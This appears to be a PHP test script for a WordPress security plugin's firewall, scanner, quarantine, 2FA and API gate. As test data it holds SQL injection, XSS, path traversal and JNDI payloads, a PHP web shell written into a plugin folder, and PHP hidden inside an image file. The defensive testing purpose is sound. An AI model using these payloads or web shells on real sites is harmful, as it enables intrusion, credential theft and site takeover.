<?php
/** php tests/run.php */
error_reporting( E_ALL );
require __DIR__ . '/stubs.php';
$plugin = dirname( __DIR__ ) . '/';
define( 'MWS_PLUGIN_DIR', $plugin );
define( 'MWS_PLUGIN_FILE', $plugin . 'wp-security-pack.php' );
define( 'MWS_QUARANTINE_DIR', WP_CONTENT_DIR . '/mws-quarantine' );
function mws_safe_mode() { return false; }
foreach ( glob( $plugin . 'includes/class-mws-*.php' ) as $f ) {
	if ( false === strpos( $f, 'class-mws-cli' ) ) {
		require_once $f;
	}
}
$GLOBALS['wp_version'] = '6.8';

$pass = 0;
$fail = 0;
function t( $name, $ok ) {
	global $pass, $fail;
	if ( $ok ) { $pass++; } else { $fail++; echo "FAIL: $name\n"; }
}
function settings( array $v = array() ) {
	$GLOBALS['opt'] = array();
	$GLOBALS['tr']  = array();
	MWS_Settings::flush();
	if ( $v ) { MWS_Settings::update( $v ); }
}

/* Firewall: ordinary traffic passes */
foreach ( array(
	"O'Brien", "It's #1 -- really", "p@ss'w0rd#!", '#ff0000', 'Tom & Jerry = friends', 'Please select a gift from our store',
	'update your settings', 'delete from my list', 'sleep(8) hours a night', 'The union select committee met', "and 1 = 2 are numbers",
	'onion = tasty', '<p><a href="https://x.com">link</a></p>', '../style.css', "rock'n'roll", 'SELECT an option', 'javascript: the good parts',
	'Dear sir; drop table tennis from the schedule', '{"widgets":[{"text":"Hello"}]}',
) as $ok ) {
	t( "allows: $ok", '' === MWS_Firewall::match( $ok ) );
}
/* Firewall: attacks are caught */
foreach ( array(
	"1' OR '1'='1", "admin' or 1=1-- ", '1 UNION SELECT user_login,user_pass FROM wp_users', '-1 union/**/all/**/select 1,2,3', '1%20UNION%20SELECT%201,2',
	"1' AND SLEEP(5)#", '1; select sleep(5)', "x'; DROP TABLE wp_posts;--", '1 AND (SELECT * FROM information_schema.tables)', "' UNION SELECT load_file('/etc/passwd')",
	'<script>alert(1)</script>', '<img src=x onerror=alert(1)>', '"><svg/onload=alert(1)>', 'javascript:alert(document.cookie)', '<a href="javascript:fetch(1)">x</a>',
	'../../../../etc/passwd', 'php://filter/convert.base64-encode/resource=wp-config.php', '<?php system($_GET[1]); ?>', '${jndi:ldap://evil/a}',
) as $bad ) {
	t( "blocks: $bad", '' !== MWS_Firewall::match( $bad ) );
}

/* Firewall request flow */
settings();
$_SERVER = array( 'REMOTE_ADDR' => '198.51.100.7', 'REQUEST_URI' => '/wp-login.php', 'REQUEST_METHOD' => 'POST' );
$_GET = $_COOKIE = array();
$_POST = array( 'log' => 'admin', 'pwd' => "' or '1'='1 <script>" );
$died = false;
try { MWS_Firewall::run(); } catch ( Test_Die $e ) { $died = true; }
t( 'password field is never inspected', ! $died );
$_POST = array( 'q' => '<script>x</script>' );
$GLOBALS['logged_in'] = true; $GLOBALS['user_caps'] = array( 'edit_posts' );
$died = false;
try { MWS_Firewall::run(); } catch ( Test_Die $e ) { $died = true; }
t( 'editors (Elementor users) are not inspected', ! $died );
$GLOBALS['logged_in'] = false; $GLOBALS['user_caps'] = array();
$died = false;
try { MWS_Firewall::run(); } catch ( Test_Die $e ) { $died = true; }
t( 'anonymous attack is blocked', $died );
for ( $i = 0; $i < 10; $i++ ) { try { MWS_Firewall::run(); } catch ( Test_Die $e ) {} }
t( 'repeat attacker is banned temporarily', MWS_Firewall::is_banned( '198.51.100.7' ) );
MWS_Firewall::unban( '198.51.100.7' );
t( 'unban works', ! MWS_Firewall::is_banned( '198.51.100.7' ) );
settings( array( 'firewall_mode' => 'log' ) );
$died = false;
try { MWS_Firewall::run(); } catch ( Test_Die $e ) { $died = true; }
t( 'log-only mode does not block', ! $died );

/* Client IP */
settings();
$_SERVER = array( 'REMOTE_ADDR' => '198.51.100.7', 'HTTP_X_FORWARDED_FOR' => '1.2.3.4', 'HTTP_CF_CONNECTING_IP' => '5.6.7.8' );
t( 'spoofed headers ignored', '198.51.100.7' === MWS_DB::get_ip() );
$_SERVER['REMOTE_ADDR'] = '104.16.1.1';
t( 'real Cloudflare header trusted', '5.6.7.8' === MWS_DB::get_ip() );
settings( array( 'trusted_proxies' => '10.0.0.0/8' ) );
$_SERVER = array( 'REMOTE_ADDR' => '10.1.1.1', 'HTTP_X_FORWARDED_FOR' => '6.6.6.6, 203.0.113.9' );
t( 'trusted proxy uses rightmost client', '203.0.113.9' === MWS_DB::get_ip() );
t( 'IPv6 CIDR', MWS_DB::ip_matches( '2606:4700::1', '2606:4700::/32' ) && ! MWS_DB::ip_matches( '2607::1', '2606:4700::/32' ) );

/* API gate */
settings( array( 'api_mode' => 'strict' ) );
$_SERVER = array( 'REQUEST_METHOD' => 'POST' ); $_GET = array();
$GLOBALS['wp'] = (object) array( 'query_vars' => array( 'rest_route' => '/elementor/v1/globals' ) );
$GLOBALS['logged_in'] = true;
t( 'Elementor editor passes when signed in (strict)', null === MWS_API_Security::authenticate( null ) );
$GLOBALS['wp']->query_vars['rest_route'] = '/wp/v2/pages/5';
t( 'block editor passes when signed in', true === MWS_API_Security::authenticate( true ) );
$GLOBALS['logged_in'] = false;
t( 'anonymous blocked in strict', is_wp_error( MWS_API_Security::authenticate( null ) ) );
$GLOBALS['wp']->query_vars['rest_route'] = '/contact-form-7/v1/contact-forms/1/feedback';
t( 'allowed namespace passes', null === MWS_API_Security::authenticate( null ) );
$GLOBALS['wp']->query_vars['rest_route'] = '/wp/v2/posts';
$read = MWS_API_Security::create_key( 'r', 'read' );
$_SERVER['HTTP_X_API_KEY'] = $read;
t( 'read key cannot write', is_wp_error( MWS_API_Security::authenticate( null ) ) );
$_SERVER['REQUEST_METHOD'] = 'GET';
t( 'read key can read', null === MWS_API_Security::authenticate( null ) );
t( 'key is stored hashed', false === strpos( json_encode( $GLOBALS['opt'] ), $read ) );
$_SERVER['HTTP_X_API_KEY'] = 'wrong';
t( 'wrong key rejected', is_wp_error( MWS_API_Security::authenticate( null ) ) );
t( 'smart: public posts open', ! MWS_API_Security::is_protected( '/wp/v2/posts', 'GET', 'smart' ) );
t( 'smart: users hidden', MWS_API_Security::is_protected( '/wp/v2/users', 'GET', 'smart' ) );
t( 'smart: anonymous write blocked', MWS_API_Security::is_protected( '/wp/v2/posts', 'POST', 'smart' ) );
t( 'smart: third-party forms open', ! MWS_API_Security::is_protected( '/my-plugin/v1/form', 'POST', 'smart' ) );

/* Upgrade from 3.x */
settings();
$GLOBALS['opt'] = array( 'mws_api_protect_enabled' => 1, 'mws_api_secret_key' => 'oldkey123', 'mws_firewall_enabled' => '' );
MWS_Settings::flush();
MWS_Settings::migrate();
t( 'migration keeps protection', 'strict' === MWS_Settings::get( 'api_mode' ) );
t( 'migration keeps disabled firewall', 0 === MWS_Settings::get( 'firewall_enabled' ) );
t( 'migration hashes old key', 1 === count( MWS_API_Security::get_keys() ) && ! isset( $GLOBALS['opt']['mws_api_secret_key'] ) );

/* Two-factor: RFC 6238 test vector (secret "12345678901234567890", T=59) */
$rfc = 'GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ';
t( 'TOTP matches RFC 6238', '287082' === MWS_Two_Factor::code_at( $rfc, 1 ) );
$secret = MWS_Two_Factor::generate_secret();
$now    = MWS_Two_Factor::code_at( $secret, (int) floor( time() / 30 ) );
t( 'wrong code does not enable', false === MWS_Two_Factor::enable( 7, $secret, $now === '000000' ? '111111' : '000000' ) );
$backup = MWS_Two_Factor::enable( 7, $secret, $now );
t( 'enables with 8 backup codes', is_array( $backup ) && 8 === count( $backup ) );
t( 'secret is not stored in clear', false === strpos( get_user_meta( 7, 'mws_2fa_secret' ), $secret ) );
t( 'code accepted once', MWS_Two_Factor::consume( 7, $now ) );
t( 'code cannot be replayed', ! MWS_Two_Factor::consume( 7, $now ) );
t( 'backup code accepted once', MWS_Two_Factor::consume( 7, $backup[0] ) && ! MWS_Two_Factor::consume( 7, $backup[0] ) );
$_POST = array();
t( 'login without code refused', is_wp_error( MWS_Two_Factor::check_code( new WP_User( 7 ), 'u', 'p' ) ) );
$_POST = array( 'mws_otp' => $backup[1] );
t( 'login with code allowed', MWS_Two_Factor::check_code( new WP_User( 7 ), 'u', 'p' ) instanceof WP_User );

/* Lockout */
settings();
$_SERVER = array( 'REMOTE_ADDR' => '198.51.100.8' );
for ( $i = 0; $i < 5; $i++ ) { MWS_Login::record_failure( 'admin' ); }
t( 'locked out after 5 failures', is_wp_error( MWS_Login::enforce_lockout( new WP_User(), 'admin' ) ) );
MWS_Login::clear( '198.51.100.8' );
t( 'lockout clears', MWS_Login::enforce_lockout( new WP_User(), 'admin' ) instanceof WP_User );

/* Uploads */
foreach ( array( 'shell.php', 'shell.php.jpg', 'a.PHTML', '.htaccess' ) as $n ) { t( "bad name $n", MWS_Upload_Guard::has_dangerous_name( $n ) ); }
foreach ( array( 'sh.png', 'photo.jpg', 'my.holiday.jpeg', 'report.pdf' ) as $n ) { t( "good name $n", ! MWS_Upload_Guard::has_dangerous_name( $n ) ); }
file_put_contents( ABSPATH . 'img.jpg', "GIF89a" . str_repeat( 'x', 70000 ) . "<?php eval(1);" );
t( 'PHP hidden deep in an image is found', MWS_Upload_Guard::file_contains_php( ABSPATH . 'img.jpg' ) );
file_put_contents( WP_CONTENT_DIR . '/uploads/.htaccess', "Options -Indexes\n" );
MWS_Upload_Guard::ensure_uploads_lock();
$ht = file_get_contents( WP_CONTENT_DIR . '/uploads/.htaccess' );
t( 'existing htaccess rules are kept', false !== strpos( $ht, 'Options -Indexes' ) && false !== strpos( $ht, 'WP Security Pack' ) );

/* Scanner and quarantine */
settings();
@mkdir( WP_CONTENT_DIR . '/plugins/elementor', 0777, true );
file_put_contents( WP_CONTENT_DIR . '/plugins/elementor/evil.php', "<?php eval(base64_decode(\$_POST['x'])); system(\$_GET['c']);\n" );
file_put_contents( WP_CONTENT_DIR . '/uploads/index.php', "<?php\n// Silence is golden.\n" );
file_put_contents( ABSPATH . 'ua.js', "var u='Mozilla/5.0 (like Gecko) Chrome';\n" );
$state = MWS_Scanner::run_all();
$found = array();
foreach ( $GLOBALS['events'] as $e ) { if ( 'wp_mws_scan_results' === $e[0] ) { $found[ $e[1]['file_path'] ] = true; } }
t( 'scan completes', 'complete' === $state['status'] && $state['done'] === $state['total'] );
t( 'malware inside elementor folder is found', isset( $found['wp-content/plugins/elementor/evil.php'] ) );
t( 'harmless stub not flagged', ! isset( $found['wp-content/uploads/index.php'] ) );
t( 'browser user-agent text not flagged', ! isset( $found['ua.js'] ) );
file_put_contents( WP_CONTENT_DIR . '/uploads/x.php', "<?php echo 1;\n" );
t( 'any PHP file in uploads is flagged', count( MWS_Scanner::scan_relative( 'wp-content/uploads/x.php' ) ) > 0 );
t( 'findings email sent', 1 === count( $GLOBALS['mail'] ) );
t( 'quarantine refuses traversal', is_wp_error( MWS_Quarantine::quarantine_file( '../../etc/passwd' ) ) );
file_put_contents( ABSPATH . 'wp-config.php', '<?php' );
t( 'quarantine refuses wp-config', is_wp_error( MWS_Quarantine::quarantine_file( 'wp-config.php' ) ) );
$token = MWS_Quarantine::quarantine_file( 'wp-content/plugins/elementor/evil.php' );
t( 'quarantine moves file', is_string( $token ) && ! file_exists( WP_CONTENT_DIR . '/plugins/elementor/evil.php' ) );
t( 'restore returns it', true === MWS_Quarantine::restore_file( $token ) && file_exists( WP_CONTENT_DIR . '/plugins/elementor/evil.php' ) );

/* The plugin must not flag its own code */
$own = array();
$it  = new RecursiveIteratorIterator( new RecursiveDirectoryIterator( $plugin, FilesystemIterator::SKIP_DOTS ) );
foreach ( $it as $file ) {
	$p = $file->getPathname();
	if ( preg_match( '/\.(php|js)$/', $p ) && false === strpos( $p, 'class-mws-signatures' ) && false === strpos( $p, '/tests/' ) ) {
		foreach ( MWS_Scanner::scan_content( $p ) as $hit ) {
			$own[] = str_replace( $plugin, '', $p ) . ':' . $hit['line'] . ' ' . $hit['key'];
		}
	}
}
t( 'no self-detections ' . implode( '; ', $own ), ! $own );

/* Email preferences */
settings( array( 'notify_findings' => 0, 'email_recipients' => 'a@x.com, bad, b@x.com' ) );
$GLOBALS['mail'] = array();
MWS_Notifier::alert( 'notify_findings', 's', array( 'l' ) );
t( 'switched-off alert is not sent', ! $GLOBALS['mail'] );
MWS_Notifier::send_report();
t( 'report goes to valid recipients', array( 'a@x.com', 'b@x.com' ) === $GLOBALS['mail'][0][0] );

exec( 'rm -rf ' . escapeshellarg( ABSPATH ) );
echo "$pass passed, $fail failed\n";
exit( $fail ? 1 : 0 );
